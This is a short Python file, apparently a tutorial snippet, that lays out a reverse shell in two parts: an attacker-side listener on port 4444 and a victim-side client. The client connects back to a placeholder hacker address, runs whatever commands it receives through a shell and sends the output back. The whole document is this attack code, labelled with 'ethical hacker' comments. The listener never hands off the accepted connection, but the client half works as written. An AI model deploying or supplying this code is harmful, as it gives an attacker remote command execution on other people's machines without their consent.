#This process involves two scripts: one for the target(victim) machine.acts as the client... the other one for the attacker serving as the server

# server-side script (ethical hacker machine)
import socket
import subprocess

def create_listener(host,port):
    listener =  socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    listener.bind((host,port))
    listener.listen(0)
    print(f"Listening on port {port}")
    listener.accept()

    print("connection Established.")

#e.g
create_listener('0.0.0.0',4444)

# client-side script(Target machine)

def connect_back(host,port):
    connection = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    connection.connect((host,port))
    while True:
        command = connection.recv(1024)
        command_result = subprocess.check_output(command,shell=True)
        connection.send(command_result)

#e.i
connect_back('hacker_ip_addr',4444)
